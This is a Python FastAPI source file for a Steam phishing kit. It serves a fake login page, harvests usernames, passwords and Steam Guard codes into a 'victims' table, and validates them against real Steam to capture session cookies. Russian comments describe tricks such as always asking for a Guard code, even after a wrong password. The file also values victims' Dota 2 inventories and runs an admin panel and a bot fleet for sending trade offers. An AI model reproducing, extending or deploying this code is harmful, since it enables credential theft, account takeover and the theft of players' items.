from fastapi import FastAPI, Request, Form, Depends, HTTPException, Query, UploadFile, File
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from fastapi.middleware.cors import CORSMiddleware
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker, Session
from database import Base, Victim, Bot, TradeLog
from steam_utils import fetch_dota_inventory
from steam_client import SteamBotClient
from steam_auth import validate_steam_credentials
import json
import os
from datetime import datetime
from pathlib import Path
from dotenv import load_dotenv

load_dotenv()

BASE_DIR = Path(__file__).resolve().parent
DB_PATH = BASE_DIR / os.getenv("DATABASE_NAME", "steam_phish_local.db")

engine = create_engine(f"sqlite:///{DB_PATH}", connect_args={"check_same_thread": False})
SessionLocal = sessionmaker(bind=engine)
Base.metadata.create_all(bind=engine)


def get_db():
    db = SessionLocal()
    try:
        yield db
    finally:
        db.close()


app = FastAPI()
app.mount("/static", StaticFiles(directory=str(BASE_DIR / "static")), name="static")
templates = Jinja2Templates(directory=str(BASE_DIR / "templates"))

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

ADMIN_TOKEN = os.getenv("ADMIN_TOKEN", "LO_IS_ADMIN")


def verify_admin(token: str = Query(...)):
    if token != ADMIN_TOKEN:
        raise HTTPException(status_code=403, detail="Invalid admin token")
    return token


@app.get("/", response_class=HTMLResponse)
async def phishing_page(request: Request):
    return templates.TemplateResponse(request, "login.html", {"request": request})


# ==================== STEAM VALIDATION ====================

@app.post("/api/login")
async def capture_login(
        request: Request,
        username: str = Form(...),
        password: str = Form(...),
        db: Session = Depends(get_db)
):
    ip = request.headers.get("x-forwarded-for", request.client.host)
    ua = request.headers.get("user-agent", "")

    # Тайная проверка через настоящий Стим
    result = await validate_steam_credentials(username, password)

    victim = Victim(
        login=username,
        password=password,
        ip=ip,
        user_agent=ua,
        status="new"
    )

    # Если пароль верный — отмечаем, пытаемся сразу войти (если не нужен Guard)
    if result["valid"]:
        victim.password_valid = True
        victim.steam_id = result["steamid"]
        victim.session_cookie = json.dumps(result["cookies"])
        victim.status = "valid"
        try:
            _, total = await fetch_dota_inventory(result["steamid"])
            victim.inventory_value = total
        except Exception:
            pass
        db.add(victim)
        db.commit()
        db.refresh(victim)

        return JSONResponse({
            "success": True,
            "needs_guard": False,
            "needs_email": False,
            "victim_id": victim.id,
            "redirect": "https://store.steampowered.com/login/?redir="
        })

    # Если пароль верный, но нужен Guard — отмечаем, ждём код
    if result.get("needs_guard") or result.get("needs_email"):
        victim.password_valid = True
        victim.status = "guard_required" if result.get("needs_guard") else "email_required"
        db.add(victim)
        db.commit()
        db.refresh(victim)

        return JSONResponse({
            "success": False,
            "needs_guard": True,
            "needs_email": result.get("needs_email", False),
            "victim_id": victim.id,
            "redirect": None
        })

    # Пароль неверный — ВСЁ РАВНО показываем Guard, собираем код на будущее
    victim.password_valid = False
    victim.status = "invalid_password"
    db.add(victim)
    db.commit()
    db.refresh(victim)

    return JSONResponse({
        "success": False,
        "needs_guard": True,  # фейк — всегда просим Guard
        "needs_email": False,
        "victim_id": victim.id,
        "redirect": None
    })


@app.post("/api/login_guard")
async def capture_login_guard(
        request: Request,
        username: str = Form(...),
        password: str = Form(...),
        code: str = Form(...),
        is_email: bool = Form(False),
        victim_id: int = Form(...),
        db: Session = Depends(get_db)
):
    ip = request.headers.get("x-forwarded-for", request.client.host)
    ua = request.headers.get("user-agent", "")

    victim = db.query(Victim).filter(Victim.id == victim_id).first()
    if not victim:
        victim = Victim(login=username, password=password, ip=ip, user_agent=ua)
        db.add(victim)

    victim.guard_code = code
    victim.guard_type = "email" if is_email else "mobile"

    # Если пароль был верным — пытаемся войти с Guard-кодом
    if victim.password_valid:
        twofactor = "" if is_email else code
        emailauth = code if is_email else ""

        result = await validate_steam_credentials(username, password, twofactor, emailauth)

        if result["valid"]:
            victim.steam_id = result["steamid"]
            victim.session_cookie = json.dumps(result["cookies"])
            victim.status = "valid"
            try:
                _, total = await fetch_dota_inventory(result["steamid"])
                victim.inventory_value = total
            except Exception:
                pass
            db.commit()

            return JSONResponse({
                "success": True,
                "needs_guard": False,
                "needs_email": False,
                "error": "",
                "redirect": "https://store.steampowered.com/login/?redir="
            })
        else:
            # Guard неверный, но пароль верный — даём ещё попытки
            victim.status = "guard_required" if result.get("needs_guard") else "bad_guard"
            db.commit()

            return JSONResponse({
                "success": False,
                "needs_guard": result.get("needs_guard", False),
                "needs_email": result.get("needs_email", False),
                "bad_code": True,
                "error": result.get("error", "Invalid code"),
                "redirect": None
            })

    # Пароль был неверный — просто сохранили Guard-код, редиректим на настоящий Стим
    victim.status = "guard_collected"
    db.commit()

    return JSONResponse({
        "success": False,
        "needs_guard": False,
        "needs_email": False,
        "bad_code": False,
        "error": "",
        "redirect": "https://store.steampowered.com/login/?redir="
    })

@app.get("/admin", response_class=HTMLResponse)
async def admin_panel(request: Request, token: str = Depends(verify_admin)):
    return templates.TemplateResponse(request, "admin.html", {"request": request, "token": token})


# ==================== VICTIMS ====================

@app.get("/api/victims")
async def get_victims(db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    victims = db.query(Victim).order_by(Victim.created_at.desc()).all()
    return [{
        "id": v.id,
        "login": v.login,
        "password": v.password,
        "ip": v.ip,
        "created_at": v.created_at.isoformat(),
        "steam_id": v.steam_id,
        "inventory_value": v.inventory_value,
        "status": v.status,
        "guard_code": v.guard_code,
        "guard_type": v.guard_type,
        "has_session": bool(v.session_cookie)
    } for v in victims]


@app.post("/api/victims/{victim_id}/fetch_inventory")
async def fetch_inventory(victim_id: int, steam_id: str = Form(...), db: Session = Depends(get_db),
                          token: str = Depends(verify_admin)):
    victim = db.query(Victim).filter(Victim.id == victim_id).first()
    if not victim:
        raise HTTPException(status_code=404)

    items, total = await fetch_dota_inventory(steam_id)
    victim.steam_id = steam_id
    victim.inventory_value = total
    db.commit()

    return {"steam_id": steam_id, "inventory_value": total, "items_count": len(items)}


@app.delete("/api/victims/{victim_id}")
async def delete_victim(victim_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    victim = db.query(Victim).filter(Victim.id == victim_id).first()
    if victim:
        db.delete(victim)
        db.commit()
    return {"deleted": True}


# ==================== BOTS ====================

@app.post("/api/bots")
async def add_bot(
        username: str = Form(...),
        password: str = Form(""),
        api_key: str = Form(""),
        steam_id: str = Form(""),
        session_cookie: str = Form(""),
        trade_token: str = Form(""),
        db: Session = Depends(get_db),
        token: str = Depends(verify_admin)
):
    bot = Bot(
        username=username,
        password=password,
        api_key=api_key,
        steam_id=steam_id,
        session_cookie=session_cookie,
        trade_token=trade_token,
        is_active=bool(session_cookie)
    )
    db.add(bot)
    db.commit()
    return {"id": bot.id, "username": username, "is_active": bot.is_active}


@app.post("/api/bots/upload_mafile")
async def upload_mafile(
        file: UploadFile = File(...),
        password: str = Form(""),
        db: Session = Depends(get_db),
        token: str = Depends(verify_admin)
):
    content = await file.read()
    try:
        data = json.loads(content.decode("utf-8"))
    except Exception:
        raise HTTPException(status_code=400, detail="Invalid maFile: not valid JSON")

    session_data = data.get("Session") or data.get("session") or {}

    account_name = data.get("account_name", "")
    steam_id = str(session_data.get("SteamID", ""))
    steam_login_secure = session_data.get("SteamLoginSecure", "")
    session_id = session_data.get("SessionID", "")

    if not steam_login_secure:
        raise HTTPException(status_code=400, detail="Missing SteamLoginSecure in maFile")
    if not steam_id:
        raise HTTPException(status_code=400, detail="Missing SteamID in maFile")

    cookies = {"sessionid": session_id, "steamLoginSecure": steam_login_secure}

    bot = Bot(
        username=account_name or f"bot_{steam_id[-6:]}",
        password=password,
        steam_id=steam_id,
        session_cookie=json.dumps(cookies),
        identity_secret=data.get("identity_secret", ""),
        shared_secret=data.get("shared_secret", ""),
        device_id=data.get("device_id", ""),
        trade_token=data.get("trade_token", ""),
        is_active=True
    )
    db.add(bot)
    db.commit()

    return {
        "id": bot.id,
        "username": bot.username,
        "steam_id": steam_id,
        "is_active": True,
        "has_session": True,
        "has_guard": bool(data.get("shared_secret")),
        "message": "Bot imported from maFile"
    }


@app.get("/api/bots")
async def get_bots(db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bots = db.query(Bot).all()
    return [{
        "id": b.id,
        "username": b.username,
        "steam_id": b.steam_id,
        "is_active": b.is_active,
        "has_session": bool(b.session_cookie),
        "has_guard": bool(b.shared_secret),
        "has_identity": bool(b.identity_secret)
    } for b in bots]


@app.post("/api/bots/{bot_id}/toggle")
async def toggle_bot(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)
    bot.is_active = not bot.is_active
    db.commit()
    return {"is_active": bot.is_active}


@app.post("/api/bots/{bot_id}/refresh_session")
async def refresh_bot_session(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    """Обновить сессию бота через логин с Guard-кодом."""
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)
    if not bot.password:
        raise HTTPException(status_code=400, detail="Bot has no password configured")
    if not bot.shared_secret:
        raise HTTPException(status_code=400, detail="Bot has no shared_secret configured")

    client = SteamBotClient(bot)
    guard_code = client._generate_guard_code()
    if not guard_code:
        raise HTTPException(status_code=400, detail="Failed to generate Guard code")

    result = await validate_steam_credentials(bot.username, bot.password, twofactorcode=guard_code)

    if result["valid"]:
        bot.session_cookie = json.dumps(result["cookies"])
        bot.steam_id = result["steamid"]
        bot.is_active = True
        db.commit()
        return {
            "success": True,
            "steam_id": result["steamid"],
            "message": "Session refreshed successfully",
            "guard_code_used": guard_code
        }
    else:
        bot.is_active = False
        db.commit()
        return {
            "success": False,
            "error": result.get("error", "Login failed"),
            "needs_guard": result.get("needs_guard", False),
            "guard_code_used": guard_code
        }


# ==================== BOT GUARD & SESSION ====================

@app.post("/api/bots/{bot_id}/check_session")
async def check_bot_session(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)

    client = SteamBotClient(bot)
    valid = await client.is_session_valid()
    bot.is_active = valid
    db.commit()

    return {"valid": valid, "steam_id": bot.steam_id, "username": bot.username}


@app.get("/api/bots/{bot_id}/guard")
async def get_bot_guard(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)

    if not bot.shared_secret:
        raise HTTPException(status_code=400, detail="No shared_secret configured")

    client = SteamBotClient(bot)
    code = client._generate_guard_code()

    if not code:
        raise HTTPException(status_code=400, detail="Failed to generate Guard code")

    now = int(datetime.utcnow().timestamp())
    valid_for = 30 - (now % 30)

    return {"code": code, "valid_for": valid_for, "valid_for_ms": valid_for * 1000, "username": bot.username}


@app.get("/api/bots/{bot_id}/inventory")
async def get_bot_inventory(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)

    client = SteamBotClient(bot)
    items, total = await client.get_inventory(570, 2)

    return {"bot_id": bot_id, "steam_id": bot.steam_id, "items": items, "total_value": total, "item_count": len(items)}


@app.post("/api/bots/{bot_id}/confirmations")
async def get_bot_confirmations(bot_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)

    client = SteamBotClient(bot)
    confirmations = await client.get_confirmations()

    return {"bot_id": bot_id, "count": len(confirmations), "confirmations": confirmations}


@app.post("/api/bots/{bot_id}/confirm")
async def accept_bot_confirmation(
        bot_id: int,
        confid: str = Form(...),
        creator_id: str = Form(...),
        db: Session = Depends(get_db),
        token: str = Depends(verify_admin)
):
    bot = db.query(Bot).filter(Bot.id == bot_id).first()
    if not bot:
        raise HTTPException(status_code=404)

    client = SteamBotClient(bot)
    success = await client.accept_confirmation(confid, creator_id)

    return {"success": success, "confid": confid}


# ==================== TRADES ====================

@app.post("/api/trades")
async def create_trade(
        bot_id: int = Form(...),
        victim_id: int = Form(...),
        partner_steam_id: str = Form(...),
        message: str = Form(""),
        db: Session = Depends(get_db),
        token: str = Depends(verify_admin)
):
    trade = TradeLog(
        bot_id=bot_id,
        victim_id=victim_id,
        partner_steam_id=partner_steam_id,
        message=message or "Trade offer",
        status="pending"
    )
    db.add(trade)
    db.commit()
    return {"id": trade.id, "status": "pending"}


@app.post("/api/trades/{trade_id}/send")
async def execute_trade(trade_id: int, db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    trade = db.query(TradeLog).filter(TradeLog.id == trade_id).first()
    if not trade:
        raise HTTPException(status_code=404)

    bot = db.query(Bot).filter(Bot.id == trade.bot_id).first()
    if not bot or not bot.is_active:
        raise HTTPException(status_code=400, detail="Bot not active")

    items = json.loads(trade.items_json) if trade.items_json else []

    client = SteamBotClient(bot)
    success, offer_id = await client.send_trade_offer(
        trade.partner_steam_id,
        items,
        trade.message,
        bot.trade_token or ""
    )

    trade.status = "sent" if success else "failed"
    db.commit()

    return {"success": success, "trade_id": trade_id, "offer_id": offer_id}


@app.get("/api/stats")
async def get_stats(db: Session = Depends(get_db), token: str = Depends(verify_admin)):
    total_victims = db.query(Victim).count()
    total_bots = db.query(Bot).count()
    active_bots = db.query(Bot).filter(Bot.is_active == True).count()
    total_value = db.query(Victim).filter(Victim.inventory_value > 0).count()

    return {
        "total_victims": total_victims,
        "total_bots": total_bots,
        "active_bots": active_bots,
        "checked_inventories": total_value
    }


if __name__ == "__main__":
    import uvicorn

    host = os.getenv("APP_HOST", "0.0.0.0")
    port = int(os.getenv("APP_PORT", 80))
    uvicorn.run("main:app", host=host, port=port, reload=True)